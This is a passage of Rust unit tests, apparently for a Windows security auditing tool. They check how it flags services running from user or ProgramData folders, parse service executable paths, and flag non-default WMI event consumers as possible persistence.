        assert!(d.iter().all(|d| d.kind != drift::DriftKind::Removed), "{d:?}");
    }

    #[test]
    fn services_in_user_folders() {
        let m = meta("os.persistence.services");
        let svc = |p: &str| Service { name: "s".into(), path: p.into(), account: "LocalSystem".into() };
        assert_eq!(evaluate_services(&m, &[svc(r#""C:\Program Files\X\x.exe""#)])[0].status, Status::Pass);
        assert_eq!(evaluate_services(&m, &[svc(r"C:\Users\bob\AppData\Roaming\x.exe")])[0].status, Status::Warn);
        assert_eq!(evaluate_services(&m, &[svc(r#""C:\ProgramData\Updater\u.exe" -svc"#)])[0].status, Status::Warn);
        // Arguments that mention ProgramData do not count; only the binary's folder does.
        let nvidia = r#""C:\Program Files\NVIDIA Corporation\NvContainer\nvcontainer.exe" -f "C:\ProgramData\NVIDIA\x.log""#;
        assert_eq!(evaluate_services(&m, &[svc(nvidia)])[0].status, Status::Pass);
        let defender = r#""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe""#;
        assert_eq!(evaluate_services(&m, &[svc(defender)])[0].status, Status::Pass);
    }

    #[test]
    fn service_executable() {
        assert_eq!(executable_of(r#""C:\Program Files\A B\a.exe" -x"#), r"C:\Program Files\A B\a.exe");
        assert_eq!(executable_of(r"C:\Windows\system32\svchost.exe -k netsvcs -p"), r"C:\Windows\system32\svchost.exe");
        assert_eq!(executable_of(r"C:\WINDOWS\System32\drivers\x.sys"), r"C:\WINDOWS\System32\drivers\x.sys");
        assert_eq!(executable_of(r"C:\Program Files\App\Check Status.bat"), r"C:\Program Files\App\Check Status.bat");
        assert_eq!(executable_of(r"%ProgramFiles%\App\run.CMD -quiet"), r"%ProgramFiles%\App\run.CMD");
        assert_eq!(executable_of(r"C:\Windows\cmd /c C:\x\run.bat"), r"C:\Windows\cmd");
        assert_eq!(executable_of(r"cmd /c run.bat"), "cmd");
        assert_eq!(executable_of(r"C:\tools\x.batch arg"), r"C:\tools\x.batch");
    }

    #[test]
    fn wmi_consumers() {
        let m = meta("os.persistence.wmi_consumers");
        let default = ("NTEventLogEventConsumer".to_string(), "SCM Event Log Consumer".to_string());
        assert_eq!(evaluate_wmi_consumers(&m, std::slice::from_ref(&default))[0].status, Status::Pass);
        let odd = ("CommandLineEventConsumer".to_string(), "Updater".to_string());
        let f = evaluate_wmi_consumers(&m, &[default, odd]);
        assert_eq!((f.len(), f[0].status), (1, Status::Warn));
    }
}
